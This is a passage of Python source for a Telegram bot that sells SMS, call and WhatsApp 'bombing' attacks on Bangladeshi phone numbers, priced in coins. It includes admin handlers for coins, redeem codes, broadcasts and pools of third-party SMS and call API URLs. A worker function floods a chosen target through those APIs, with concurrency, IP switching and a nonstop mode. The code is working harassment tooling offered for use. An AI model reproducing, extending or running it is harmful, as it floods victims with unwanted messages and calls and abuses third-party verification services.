    if data == "rakib_gift:all25":
        with db() as con:
            cur = con.execute("UPDATE users SET credits = credits + 25 WHERE is_banned = 0")
            con.commit()
        await push_admin_update_to_users("Gift Drop: +25 Coins")
        txt, kb = _build_rakib_gift_payload()
        return await safe_edit_or_send(q, f"💥 **+25 {name_design('Coins')} -> {cur.rowcount}!**\n\n{txt}", reply_markup=kb)

    if data == "rakib_gift:all100":
        with db() as con:
            cur = con.execute("UPDATE users SET credits = credits + 100 WHERE is_banned = 0")
            con.commit()
        await push_admin_update_to_users("Gift Drop: +100 Coins")
        txt, kb = _build_rakib_gift_payload()
        return await safe_edit_or_send(q, f"🔥 **+100 {name_design('Coins')} -> {cur.rowcount}!**\n\n{txt}", reply_markup=kb)

    if data == "rakib_gift:code50":
        code_str = "RAKIBX" + "".join(random.choices(string.ascii_uppercase + string.digits, k=4))
        with db() as con:
            con.execute("INSERT OR REPLACE INTO redeem_codes(code,credits,max_uses,used_count,enabled) VALUES(?,?,?,0,1)", (code_str, 50, 200))
            con.commit()
        await push_admin_update_to_users(f"New Redeem Code: `{code_str}` (+50 Coins)")
        txt, kb = _build_rakib_gift_payload()
        return await safe_edit_or_send(q, f"🎟️ `{code_str}` (+50)\n\n{txt}", reply_markup=kb)

    if data == "rakib_gift:custom_uid":
        context.user_data["admin_action"] = "rakib_gift_user_amount"
        return await q.message.reply_text(f"💥 **{name_design('Send')} `<UserID> <Coins>`:**", parse_mode="Markdown")

    if data.startswith("usr_mgr:"):
        parts = data.split(":")
        sub_cmd = parts[1]
        t_uid = int(parts[2])
        if sub_cmd == "inspect":
            txt, kb = _build_user_inspect_card(t_uid)
            return await safe_edit_or_send(q, txt, reply_markup=kb)
        if sub_cmd == "add_coin":
            context.user_data["mgr_target_uid"] = t_uid
            context.user_data["admin_action"] = "mgr_add_coin_amount"
            return await q.message.reply_text(f"🩸 **{name_design('Send Coin amount for')} `{t_uid}`:**", parse_mode="Markdown")
        if sub_cmd == "add_sub":
            context.user_data["mgr_target_uid"] = t_uid
            context.user_data["admin_action"] = "mgr_add_sub_days"
            return await q.message.reply_text(f"⚔️ **{name_design('Send VIP days for')} `{t_uid}`:**", parse_mode="Markdown")

    if data == "adm:coin_rules":
        context.user_data.pop("admin_action", None)
        txt = (
            f"{build_dangerous_header('COIN ENGINE RULES')}\n"
            f"◈ 🩸 **{name_design('Start')}:** `{get_initial_coins()}`\n"
            f"◈ 💥 **{name_design('Bonus')}:** `+{get_bonus_coins()}`\n"
            f"◈ ⚔️ **{name_design('Cost')}:** `-{get_bombing_cost()}`\n"
            f"◈ ⏰ **{name_design('Hours')}:** `{get_bonus_hours()}`"
        )
        return await safe_edit_or_send(q, txt, reply_markup=coin_rules_keyboard())

    if data == "coinrule:set_start":
        context.user_data["admin_action"] = "set_coin_start"
        return await q.message.reply_text(f"🩸 **{name_design('Send Start Coin')}:**", parse_mode="Markdown")

    if data == "coinrule:set_bonus":
        context.user_data["admin_action"] = "set_coin_bonus"
        return await q.message.reply_text(f"💥 **{name_design('Send Bonus Coin')}:**", parse_mode="Markdown")

    if data == "coinrule:set_cost":
        context.user_data["admin_action"] = "set_coin_cost"
        return await q.message.reply_text(f"⚔️ **{name_design('Send Attack Cost (`1` or `0`')}):**", parse_mode="Markdown")

    if data == "coinrule:set_hours":
        context.user_data["admin_action"] = "set_coin_hours"
        return await q.message.reply_text(f"⏰ **{name_design('Send Bonus Cooldown Hours')}:**", parse_mode="Markdown")

    if data == "coinrule:reset":
        set_setting("initial_coins", str(INITIAL_CREDITS))
        set_setting("bonus_coins", str(DAILY_BONUS_CREDITS))
        set_setting("bombing_cost", str(BOMBING_POINT_COST))
        set_setting("bonus_hours", str(DAILY_BONUS_HOURS))
        set_setting("free_all_mode", "off")
        await push_admin_update_to_users("Coin rules reset to default")
        return await safe_edit_or_send(q, f"🔥 **{name_design('Coin rules reset')}!**", reply_markup=coin_rules_keyboard())

    if data.startswith("delapi:"):
        _, tbl_name, row_id_s = data.split(":", 2)
        row_id = int(row_id_s)
        if tbl_name in ("custom_sms_apis", "sms_apis", "whatsapp_apis"):
            with db() as con:
                con.execute(f"DELETE FROM {tbl_name} WHERE id=?", (row_id,))
                con.commit()
        return await safe_edit_or_send(q, f"🗑️ **{name_design('Removed')} #{row_id}!**", reply_markup=admin_keyboard())

    if data.startswith("delcall:"):
        call_id = int(data.split(":", 1)[1])
        with db() as con:
            con.execute("DELETE FROM call_apis WHERE id=?", (call_id,))
            con.commit()
        t, kb = _build_call_api_payload()
        return await safe_edit_or_send(q, f"🗑️ **{name_design('Removed')} #{call_id}!**\n\n{t}", reply_markup=kb)

    if data.startswith("delprot:"):
        p_num = data.split(":", 1)[1]
        with db() as con:
            con.execute("DELETE FROM protected_numbers WHERE phone=?", (p_num,))
            con.commit()
        t, kb = _build_protect_nums_payload()
        return await safe_edit_or_send(q, f"🗑️ **{name_design('Removed')} `{p_num}`!**\n\n{t}", reply_markup=kb)

    if data.startswith("delrc:"):
        rc_code = data.split(":", 1)[1]
        with db() as con:
            con.execute("DELETE FROM redeem_codes WHERE code=?", (rc_code,))
            con.execute("DELETE FROM user_redemptions WHERE code=?", (rc_code,))
            con.commit()
        t, kb = _build_redeem_codes_payload()
        return await safe_edit_or_send(q, f"🗑️ **{name_design('Removed')} `{rc_code}`!**\n\n{t}", reply_markup=kb)

    if data == "reset_welcome:default":
        set_setting("welcome", DEFAULT_WELCOME_MSG)
        await push_admin_update_to_users("Welcome message reset")
        return await safe_edit_or_send(q, f"🗑️ **{name_design('Welcome reset')}!**", reply_markup=admin_keyboard())

    if data == "resetlbl:all":
        for k, v in DEFAULT_LABELS.items():
            set_setting(f"label_{k}", v)
        await push_admin_update_to_users("Button labels updated")
        return await safe_edit_or_send(q, f"🗑️ **{name_design('Labels reset')}!**", reply_markup=labels_keyboard())

    if data.startswith("reset_usr:"):
        _, kind, t_uid_s = data.split(":", 2)
        t_uid = int(t_uid_s)
        _ensure_user_record_by_id(t_uid)
        with db() as con:
            if kind == "credits":
                con.execute("UPDATE users SET credits=0 WHERE user_id=?", (t_uid,))
            con.commit()
        txt, kb = _build_user_inspect_card(t_uid)
        return await safe_edit_or_send(q, txt, reply_markup=kb)

    if data == "adm:api_tester":
        context.user_data["admin_action"] = "live_api_test_code"
        return await safe_edit_or_send(q, f"{build_dangerous_header('API LIVE TESTER')}\n{name_design('Paste API code or URL')}:", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")]]))

    if data == "adm:genie_lab":
        context.user_data.pop("admin_action", None)
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"🎟️ {name_design('Random Code')}", callback_data="genie:rand_code"),
             InlineKeyboardButton(f"💥 {name_design('Bulk Gift (+5)')}", callback_data="genie:bulk_gift5")],
            [InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")]
        ])
        return await safe_edit_or_send(q, build_dangerous_header("GENIE LAB"), reply_markup=kb)

    if data == "genie:rand_code":
        code_str = "RAKIBX" + "".join(random.choices(string.ascii_uppercase + string.digits, k=5))
        with db() as con:
            con.execute("INSERT OR REPLACE INTO redeem_codes(code,credits,max_uses,used_count,enabled) VALUES(?,?,?,0,1)", (code_str, 15, 50))
            con.commit()
        await push_admin_update_to_users(f"New Code `{code_str}` (+15 Coins)")
        return await safe_edit_or_send(q, f"🎟️ `{code_str}` (+15)", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton(f"⬅️ {name_design('Genie Lab')}", callback_data="adm:genie_lab")]]))

    if data == "genie:bulk_gift5":
        with db() as con:
            cur = con.execute("UPDATE users SET credits = credits + 5 WHERE is_banned = 0")
            con.commit()
        await push_admin_update_to_users("Bulk Gift: +5 Coins")
        return await safe_edit_or_send(q, f"💥 **+5 {name_design('Coins')} -> {cur.rowcount}!**", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton(f"⬅️ {name_design('Genie Lab')}", callback_data="adm:genie_lab")]]))

    if data == "adm:live_logs":
        top_pct = max((m.get("pct", 0) for m in BACKGROUND_JOB_META.values()), default=0)
        m = await q.message.reply_text(
            _format_live_watch_payload(pct=top_pct),
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton(f"☠️ {name_design('Stop Watch')}", callback_data="adm:stop_live_logs")]])
        )
        ACTIVE_LIVE_WATCHERS[m.chat_id] = m.message_id
        return

    if data == "adm:stop_live_logs":
        ACTIVE_LIVE_WATCHERS.pop(q.message.chat_id, None)
        return await safe_edit_or_send(q, f"☠️ **{name_design('Live Watch Stopped')}**.", reply_markup=admin_keyboard())

    if data == "adm:sys_fixer":
        init_db()
        CANCEL_REQUESTS.clear()
        return await safe_edit_or_send(q, f"⚔️ **{name_design('System Checked & Healed')}!**", reply_markup=admin_keyboard())

    if data == "adm:set_welcome":
        context.user_data["admin_action"] = "set_welcome_msg"
        return await q.message.reply_text(f"✏️ **{name_design('Send new Welcome text')}:**", parse_mode="Markdown")

    if data == "adm:logs":
        return await safe_edit_or_send(q, _format_live_logs_card(), reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton(f"⬅️ {name_design('Admin Menu')}", callback_data="adm:home")]]))

    if data == "adm:toggle_bot":
        ns = "off" if setting("bot_status", "on").lower() == "on" else "on"
        set_setting("bot_status", ns)
        await push_admin_update_to_users(f"User Bot Status -> {ns.upper()}")
        return await safe_edit_or_send(q, f"💥 **{name_design('User Bot')}: {ns.upper()}**", reply_markup=admin_keyboard())

    if data == "adm:toggle_mode":
        nm = "set" if setting("request_mode", "user").lower() == "user" else "user"
        set_setting("request_mode", nm)
        await push_admin_update_to_users(f"Request Mode -> {nm.upper()}")
        return await safe_edit_or_send(q, f"🔁 **{name_design('Mode')}: {nm.upper()}**", reply_markup=admin_keyboard())

    if data == "adm:set_fixed":
        context.user_data["admin_action"] = "set_fixed_count"
        return await q.message.reply_text(f"📌 **{name_design('Send Fixed Count')}:**", parse_mode="Markdown")

    if data == "adm:set_limit":
        context.user_data["admin_action"] = "set_limit"
        return await q.message.reply_text(f"⚔️ **{name_design('Send Max Limit')}:**", parse_mode="Markdown")

    if data == "adm:run_call":
        context.user_data["admin_action"] = "admin_call_phone"
        return await q.message.reply_text(f"📞 **{name_design('Send 11-digit number')}:**", parse_mode="Markdown")

    if data == "adm:run_sms":
        context.user_data["admin_action"] = "admin_sms_phone"
        return await q.message.reply_text(f"📩 **{name_design('Send 11-digit number')}:**", parse_mode="Markdown")

    if data == "adm:run_custom_sms":
        context.user_data["admin_action"] = "admin_custom_sms_phone"
        return await q.message.reply_text(f"✉️ **{name_design('Send 11-digit number')}:**", parse_mode="Markdown")

    if data == "adm:run_wa":
        context.user_data["admin_action"] = "admin_wa_phone"
        return await q.message.reply_text(f"💬 **{name_design('Send 11-digit number')}:**", parse_mode="Markdown")

    if data == "adm:custom_sms_apis":
        t, kb = _build_api_manager_payload("custom_sms_apis", "CUSTOM SMS BOX", "addcsmsapi:start", len(BUILTIN_CUSTOM_SMS_APIS))
        return await safe_edit_or_send(q, t, reply_markup=kb)

    if data == "addcsmsapi:start":
        context.user_data["admin_action"] = "add_custom_sms_api_code"
        return await q.message.reply_text(f"✉️ **{name_design('Paste Custom SMS code/URL')}:**", parse_mode="Markdown")

    if data == "adm:sms_apis":
        t, kb = _build_api_manager_payload("sms_apis", "SMS API BOX", "addsmsapi:start", len(BUILTIN_SMS_APIS))
        return await safe_edit_or_send(q, t, reply_markup=kb)

    if data == "addsmsapi:start":
        context.user_data["admin_action"] = "add_sms_api_code"
        return await q.message.reply_text(f"⚡ **{name_design('Paste SMS API code/URL')}:**", parse_mode="Markdown")

    if data == "adm:call_apis":
        t, kb = _build_call_api_payload()
        return await safe_edit_or_send(q, t, reply_markup=kb)

    if data == "addcallapi:start":
        context.user_data["admin_action"] = "add_call_api"
        return await q.message.reply_text(f"📞 **{name_design('Send Call API URL')}:**", parse_mode="Markdown")

    if data == "adm:labels":
        return await safe_edit_or_send(q, f"✏️ **{name_design('Button Labels Box')}:**", reply_markup=labels_keyboard())

    if data.startswith("editlbl:"):
        context.user_data["admin_action"] = "set_label_value"
        context.user_data["target_label_key"] = data.split(":", 1)[1]
        return await q.message.reply_text(f"✏️ **{name_design('Send new button label')}:**", parse_mode="Markdown")

    if data == "adm:broadcast":
        context.user_data["admin_action"] = "broadcast"
        return await q.message.reply_text(f"🔥 **{name_design('Send broadcast message')}:**", parse_mode="Markdown")

    if data == "adm:codes":
        t, kb = _build_redeem_codes_payload()
        return await safe_edit_or_send(q, t, reply_markup=kb)

    if data == "addrc:start":
        context.user_data["admin_action"] = "create_redeem"
        return await q.message.reply_text(f"🎟️ **{name_design('Send')} `CODE [COINS] [USES]`:**", parse_mode="Markdown")

    if data == "adm:protect_nums":
        t, kb = _build_protect_nums_payload()
        return await safe_edit_or_send(q, t, reply_markup=kb)

    if data == "addprot:start":
        context.user_data["admin_action"] = "add_protect_number"
        return await q.message.reply_text(f"⚔️ **{name_design('Send 11-digit BD number')}:**", parse_mode="Markdown")

    return await safe_edit_or_send(q, _format_admin_panel_header(), reply_markup=admin_keyboard())


async def handle_admin_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        return
    username = update.effective_user.username or ""
    text = (update.message.text or "").strip()
    action = context.user_data.get("admin_action")

    if not action:
        clean_digits = ''.join(filter(str.isdigit, text))
        if is_valid_11_digit_bd(clean_digits) and len(text) <= 16:
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton(f"💣 {name_design('ALL IN ONE')}", callback_data=f"adm_direct:ALL_IN_ONE:{clean_digits}")],
                [InlineKeyboardButton(f"📩 {name_design('SMS')}", callback_data=f"adm_direct:SMS:{clean_digits}"),
                 InlineKeyboardButton(f"📞 {name_design('CALL')}", callback_data=f"adm_direct:CALL:{clean_digits}")],
                [InlineKeyboardButton(f"✉️ {name_design('CUSTOM SMS')}", callback_data=f"adm_direct:CUSTOM_SMS:{clean_digits}"),
                 InlineKeyboardButton(f"💬 {name_design('WA')}", callback_data=f"adm_direct:WA:{clean_digits}")],
            ])
            return await update.message.reply_text(
                f"{build_dangerous_header('TARGET LOCKED')}\n☠️ `{clean_digits}`",
                reply_markup=kb,
                parse_mode="Markdown"
            )
        if "http://" in text or "https://" in text:
            return await _execute_api_add_realtime(update.message, context, uid, username, "sms_apis", text)
        t = get_anim_tick()
        return await update.message.reply_text(_format_admin_panel_header(tick=t), reply_markup=admin_keyboard(tick=t), parse_mode="Markdown")

    context.user_data.pop("admin_action", None)

    if action == "send_start_to_uid":
        digits = ''.join(filter(str.isdigit, text))
        if not digits:
            return await update.message.reply_text(f"☠️ **{name_design('Send valid User ID')}**.", parse_mode="Markdown")
        ok, info = await send_start_to_user_bot(int(digits))
        return await update.message.reply_text(f"{'🔥' if ok else '☠️'} **{info}**", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "rakib_gift_user_amount":
        parts = text.split()
        if len(parts) < 2 or not parts[0].isdigit() or not re.fullmatch(r"[+-]?\d+", parts[1]):
            return await update.message.reply_text(f"☠️ **{name_design('Send')} `<UserID> <Coins>`**:", parse_mode="Markdown")
        t_uid, gift_c = int(parts[0]), int(parts[1])
        _ensure_user_record_by_id(t_uid)
        with db() as con:
            con.execute("UPDATE users SET credits = MAX(0, COALESCE(credits, 0) + ?) WHERE user_id = ?", (gift_c, t_uid))
            con.commit()
        await push_admin_update_to_users(f"Gift `{gift_c:+d}` Coins -> `{t_uid}`")
        return await update.message.reply_text(f"💥 **{name_design('Gift Sent')}:** `{gift_c:+d}` -> `{t_uid}`", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "mgr_add_coin_amount":
        t_uid = int(context.user_data.pop("mgr_target_uid", 0))
        if re.fullmatch(r"[+-]?\d+", text):
            _ensure_user_record_by_id(t_uid)
            with db() as con:
                con.execute("UPDATE users SET credits = MAX(0, COALESCE(credits, 0) + ?) WHERE user_id=?", (int(text), t_uid))
                con.commit()
        txt, kb = _build_user_inspect_card(t_uid)
        return await update.message.reply_text(txt, reply_markup=kb, parse_mode="Markdown")

    if action == "mgr_add_sub_days":
        t_uid = int(context.user_data.pop("mgr_target_uid", 0))
        clean_days = ''.join(filter(str.isdigit, text))
        if clean_days and int(clean_days) > 0:
            _ensure_user_record_by_id(t_uid)
            new_exp = (datetime.now(timezone.utc) + timedelta(days=int(clean_days))).isoformat()
            with db() as con:
                con.execute("UPDATE users SET sub_until=?, expiry_alert_sent=0 WHERE user_id=?", (new_exp, t_uid))
                con.commit()
        txt, kb = _build_user_inspect_card(t_uid)
        return await update.message.reply_text(txt, reply_markup=kb, parse_mode="Markdown")

    if action in ("set_coin_start", "set_coin_bonus", "set_coin_cost", "set_coin_hours"):
        if text.isdigit():
            val_i = int(text)
            key_map = {
                "set_coin_start": ("initial_coins", "Start Coin"),
                "set_coin_bonus": ("bonus_coins", "Bonus Coin"),
                "set_coin_cost": ("bombing_cost", "Attack Cost"),
                "set_coin_hours": ("bonus_hours", "Bonus Hours"),
            }
            s_key, s_label = key_map[action]
            set_setting(s_key, str(val_i))
            if s_key == "bombing_cost":
                set_setting("free_all_mode", "on" if val_i == 0 else "off")
            await push_admin_update_to_users(f"{s_label} -> `{val_i}`")
        return await update.message.reply_text(f"🔥 **{name_design('Coin rule updated')}!**", reply_markup=coin_rules_keyboard(), parse_mode="Markdown")

    if action == "admin_custom_sms_msg":
        phone = context.user_data.pop("admin_pending_phone", "")
        context.user_data.pop("admin_pending_mode", None)
        target_bot = GLOBAL_USER_APPLICATION.bot if GLOBAL_USER_APPLICATION else update.get_bot()
        launch_detached_background_job(update.effective_chat.id, phone, 1, uid, mode="CUSTOM_SMS", custom_msg=text or "Rakibx SMS", username=username, bot_instance=target_bot)
        return await update.message.reply_text(f"✉️ **{name_design('SENT 1X CUSTOM SMS')}** -> `{phone}`", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "admin_custom_count":
        digits_cnt = ''.join(filter(str.isdigit, text))
        cnt = int(digits_cnt) if digits_cnt and int(digits_cnt) > 0 else 100
        phone = context.user_data.pop("admin_pending_phone", "")
        m_val = context.user_data.pop("admin_pending_mode", "CALL")
        target_bot = GLOBAL_USER_APPLICATION.bot if GLOBAL_USER_APPLICATION else update.get_bot()
        launch_detached_background_job(update.effective_chat.id, phone, cnt, uid, mode=m_val, custom_msg="", username=username, bot_instance=target_bot)
        return await update.message.reply_text(f"☠️ **{name_design('LAUNCHED')}** `{m_val}` -> `{phone}` (**{cnt}x**)", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "live_api_test_code":
        ok, reason, fmt_code, specs, fixes = validate_api_code_strict(text)
        if not ok:
            return await update.message.reply_text(f"☠️ {name_design(reason)}", reply_markup=admin_keyboard(), parse_mode="Markdown")
        r = await _test_single_api_spec_live(specs[0], DEFAULT_AUTO_TEST_PHONE)
        return await update.message.reply_text(
            f"{build_dangerous_header('TEST DONE')}\n🔥 HTTP `{r['status']}` (`{r['ms']}ms`) | `{r['body']}`",
            reply_markup=admin_keyboard(),
            parse_mode="Markdown"
        )

    if action == "set_welcome_msg":
        set_setting("welcome", text)
        await push_admin_update_to_users("Welcome message updated")
        return await update.message.reply_text(f"🔥 **{name_design('Welcome updated')}!**", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action in ("add_custom_sms_api_code", "add_sms_api_code"):
        tbl = "custom_sms_apis" if action == "add_custom_sms_api_code" else "sms_apis"
        return await _execute_api_add_realtime(update.message, context, uid, username, tbl, text)

    if action == "add_call_api":
        m = re.search(r'(https?://[^\s"']+)', text)
        raw_u = m.group(1) if m else text.strip()
        if "{phone" not in raw_u:
            raw_u = f"{raw_u}{'&' if '?' in raw_u else '?'}phone={{phone_0}}"
        _insert_unique_call_url(raw_u)
        await push_admin_update_to_users("New Call API added")
        return await update.message.reply_text(f"🔥 **{name_design('Call API added')}!**", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "add_protect_number":
        d = ''.join(filter(str.isdigit, text))
        if is_valid_11_digit_bd(d):
            with db() as con:
                con.execute("INSERT OR REPLACE INTO protected_numbers(phone, added_at) VALUES(?,?)", (d, datetime.now(timezone.utc).isoformat()))
                con.commit()
        t, kb = _build_protect_nums_payload()
        return await update.message.reply_text(t, reply_markup=kb, parse_mode="Markdown")

    if action == "set_fixed_count" and text.isdigit() and int(text) > 0:
        set_setting("fixed_request_count", text)
        await push_admin_update_to_users(f"Fixed count -> `{text}`")
        return await update.message.reply_text(f"🔥 **{name_design('Fixed count')} -> `{text}`**", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "set_limit" and text.isdigit() and int(text) > 0:
        set_setting("max_request_limit", text)
        await push_admin_update_to_users(f"Max limit -> `{text}`")
        return await update.message.reply_text(f"🔥 **{name_design('Max limit')} -> `{text}`**", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "set_label_value":
        lk = context.user_data.pop("target_label_key", None)
        if lk:
            set_setting(f"label_{lk}", name_design(text.strip()))
            await push_admin_update_to_users("Button label updated")
        return await update.message.reply_text(f"🔥 **{name_design('Label updated')}!**", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "create_redeem":
        parts = text.split()
        code = parts[0].upper()
        cr = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 5
        us = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 100
        with db() as con:
            con.execute("INSERT OR REPLACE INTO redeem_codes(code,credits,max_uses,used_count,enabled) VALUES(?,?,?,0,1)", (code, cr, us))
            con.commit()
        await push_admin_update_to_users(f"New Redeem Code: `{code}` (+{cr})")
        return await update.message.reply_text(f"🔥 **{name_design('Code added')}:** `{code}`", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action == "broadcast" and GLOBAL_USER_APPLICATION:
        with db() as c:
            us = c.execute("SELECT user_id FROM users WHERE is_banned=0").fetchall()
        for u in us:
            try:
                await GLOBAL_USER_APPLICATION.bot.send_message(u["user_id"], f"{build_dangerous_header('BROADCAST')}\n\n{text}", parse_mode="Markdown")
            except Exception:
                pass
        return await update.message.reply_text(f"🔥 **{name_design('Broadcast sent')}!**", reply_markup=admin_keyboard(), parse_mode="Markdown")

    if action in ("admin_all_in_one_phone", "admin_call_phone", "admin_sms_phone", "admin_custom_sms_phone", "admin_wa_phone"):
        d = ''.join(filter(str.isdigit, text))
        if not is_valid_11_digit_bd(d):
            return await update.message.reply_text(f"☠️ **{name_design('Send valid 11-digit number')}**.", reply_markup=admin_keyboard())
        m_map = {
            "admin_all_in_one_phone": "ALL_IN_ONE",
            "admin_call_phone": "CALL",
            "admin_sms_phone": "SMS",
            "admin_custom_sms_phone": "CUSTOM_SMS",
            "admin_wa_phone": "WA"
        }
        return await _start_admin_attack_flow(update.message, context, uid, username, d, m_map[action])

    return await update.message.reply_text(_format_admin_panel_header(), reply_markup=admin_keyboard(), parse_mode="Markdown")


async def _nonstop_blast_worker(
    chat_id: int,
    phone: str,
    count: int,
    uid: int,
    mode: str = "CALL",
    custom_msg: str = "",
    username: str = "",
    bot_instance=None,
    nonstop: bool = False,
    coin_spent: int = 0,
    wallet_after: int = 0
):
    global TOTAL_API_FAILURES
    clean_digits = ''.join(filter(str.isdigit, phone or ""))
    if not is_valid_11_digit_bd(clean_digits):
        return
    if is_protected(clean_digits):
        sender = bot_instance or (GLOBAL_USER_APPLICATION.bot if GLOBAL_USER_APPLICATION else None)
        if sender:
            try:
                await sender.send_message(
                    chat_id=chat_id,
                    text=f"⚔️ **{name_design('BLOCKED')}:** `{clean_digits}`",
                    reply_markup=four_dot_keyboard(),
                    parse_mode="Markdown"
                )
            except Exception:
                pass
        return

    ACTIVE_TASKS.add(uid)
    CANCEL_REQUESTS.discard(uid)
    p_data = _format_phone_number(clean_digits)
    formatted_phone = p_data["with_0"]
    m_upper = mode.upper()
    effective_custom_msg = (custom_msg or "").strip() or ("Rakibx Custom Dispatch" if m_upper == "CUSTOM_SMS" else "")
    is_nonstop = nonstop or (m_upper == "ALL_IN_ONE")
    total_cycles = 1 if m_upper == "CUSTOM_SMS" else (10**12 if is_nonstop else max(1, int(count)))
    fired_total, replied_ok, no_reply_cnt, stopped, current_step = 0, 0, 0, False, 0

    active_pool = _load_active_pool(m_upper)
    BACKGROUND_JOB_META[uid] = {
        "phone": formatted_phone, "mode": m_upper, "step": 0,
        "total": total_cycles, "pct": 0, "success": 0, "failed": 0, "fired": 0
    }
    with db() as con:
        con.execute(
            "INSERT INTO history(user_id, mode, phone, count, created_at) VALUES(?,?,?,?,?)",
            (uid, m_upper, formatted_phone, 1 if m_upper == "CUSTOM_SMS" else (0 if is_nonstop else total_cycles), datetime.now(timezone.utc).isoformat())
        )
        con.commit()

    sender = bot_instance or (GLOBAL_USER_APPLICATION.bot if GLOBAL_USER_APPLICATION else None)
    stop_kb = InlineKeyboardMarkup([[InlineKeyboardButton(f"☠️ {name_design('Stop / Off Bot')}", callback_data="user:stop_task")]])
    live_msg = None
    counter_str = "∞" if is_nonstop else f"0/{total_cycles}"
    wallet_line = f"\n🩸 **{name_design('Coin Deducted')}:** `-{coin_spent}` | 💥 **{name_design('Wallet')}:** `{wallet_after}`" if coin_spent > 0 else ""

    if sender:
        try:
            t_init = get_anim_tick()
            live_msg = await sender.send_message(
                chat_id=chat_id,
                text=(
                    f"{build_dangerous_header(f'{m_upper} LIVE', tick=t_init)}\n"
                    f"☠️ `{formatted_phone}` (`{counter_str}`){wallet_line}\n"
                    f"{_build_progress_bar(0 if is_nonstop else 5, tick=t_init)}"
                ),
                reply_markup=stop_kb if is_nonstop or total_cycles > 1 else None,
                parse_mode="Markdown"
            )
        except Exception:
            live_msg = None

    mgr = _TelegramServiceManager(p_data, uid=uid, username=username, custom_msg=effective_custom_msg, sem=asyncio.Semaphore(MAX_CONCURRENT_SOCKETS))
    last_ui_sec = int(time.time())
    try:
        timeout = aiohttp.ClientTimeout(total=FAST_REQ_TIMEOUT + 0.5, connect=FAST_CONNECT_TIMEOUT)
        connector = aiohttp.TCPConnector(limit=MAX_CONCURRENT_SOCKETS, limit_per_host=PER_HOST_LIMIT, ssl=_ssl, force_close=True)
        async with aiohttp.ClientSession(auto_decompress=False, timeout=timeout, connector=connector) as session:
            if m_upper == "CUSTOM_SMS":
                await _sync_custom_sms_firebase(session, formatted_phone, effective_custom_msg)

            force_ip = False
            step_idx = 0
            while step_idx < total_cycles:
                if uid in CANCEL_REQUESTS or is_protected(formatted_phone):
                    stopped = True
                    break
                step_idx += 1

                if m_upper == "ALL_IN_ONE":
                    item_kind, item_obj = active_pool[(step_idx - 1) % len(active_pool)]
                    if item_kind == "CALL":
                        u_inj = _inject_phone_placeholders(item_obj["url"], p_data, effective_custom_msg)
                        res = await mgr._req_url(session, u_inj, api_name=item_obj["name"], force_ip_switch=force_ip, mode_tag="ALL_IN_ONE")
                    else:
                        res = await mgr._exec_http_spec_detailed(session, item_obj, "ALL_IN_ONE", force_ip_switch=force_ip)
                elif m_upper == "CALL":
                    raw_u = active_pool[(step_idx - 1) % len(active_pool)]
                    u_inj = _inject_phone_placeholders(raw_u, p_data, effective_custom_msg)
                    host_m = re.search(r"https?://([^/]+)", u_inj)
                    c_name = host_m.group(1) if host_m else f"Call_{step_idx}"
                    res = await mgr._req_url(session, u_inj, api_name=c_name, force_ip_switch=force_ip, mode_tag="CALL")
                else:
                    sp = active_pool[(step_idx - 1) % len(active_pool)]
                    res = await mgr._exec_http_spec_detailed(session, sp, m_upper, force_ip_switch=force_ip)

                fired_total += 1
                force_ip = bool(res.get("ip_switched"))
                if res.get("ok"):
                    replied_ok += 1
                else:
                    no_reply_cnt += 1
                    TOTAL_API_FAILURES += 1

                current_step = step_idx
                pct = 50 if is_nonstop else min(100, int(round((current_step / max(1, total_cycles)) * 100)))
                BACKGROUND_JOB_META[uid].update({
                    "step": current_step, "pct": pct,
                    "success": replied_ok, "failed": no_reply_cnt, "fired": fired_total
                })

                await push_realtime_request_log(
                    user_id=uid,
                    username=username,
                    target_phone=formatted_phone,
                    mode=m_upper,
                    api_name=res.get("api_name", m_upper),
                    success=bool(res.get("ok")),
                    status_code=res.get("status", "OK"),
                    placement=res.get("placement", ""),
                    method=res.get("method", ""),
                    reason=res.get("reason", ""),
                    speed_ms=res.get("speed_ms", 0),
                    pct=pct,
                    seq_no=fired_total,
                    force_push=(step_idx == 1 or stopped)
                )

                now_sec = int(time.time())
                if live_msg and (now_sec != last_ui_sec or step_idx == 1 or m_upper == "CUSTOM_SMS"):
                    last_ui_sec = now_sec
                    anim_t = now_sec + step_idx
                    cur_cnt_txt = f"{current_step} (∞)" if is_nonstop else f"{current_step}/{total_cycles}"
                    try:
                        await live_msg.edit_text(
                            f"{build_dangerous_header(f'{m_upper} STREAM', tick=anim_t)}\n"
                            f"☠️ `{formatted_phone}` (`{cur_cnt_txt}`){wallet_line}\n"
                            f"🔥 **{name_design('Fired')}:** `{fired_total}` | 💥 **{name_design('Hit')}:** `{replied_ok}` | 🩸 **IP:** `{TOTAL_IP_SWITCHES}`\n"
                            f"{_build_progress_bar(pct, tick=anim_t)}",
                            reply_markup=stop_kb if is_nonstop or total_cycles > 1 else None,
                            parse_mode="Markdown"
                        )
                    except Exception:
                        pass

                if m_upper == "CALL" and step_idx < total_cycles and uid not in CANCEL_REQUESTS:
                    await asyncio.sleep(CALL_INTERVAL_SEC)

        await flush_api_request_logs(force=True)
        end_title = "STOPPED" if stopped else ("1X CUSTOM SMS SENT" if m_upper == "CUSTOM_SMS" else "MISSION COMPLETE")
        final_card = (
            f"{build_dangerous_header(end_title)}\n"
            f"☠️ `{formatted_phone}`{wallet_line}\n"
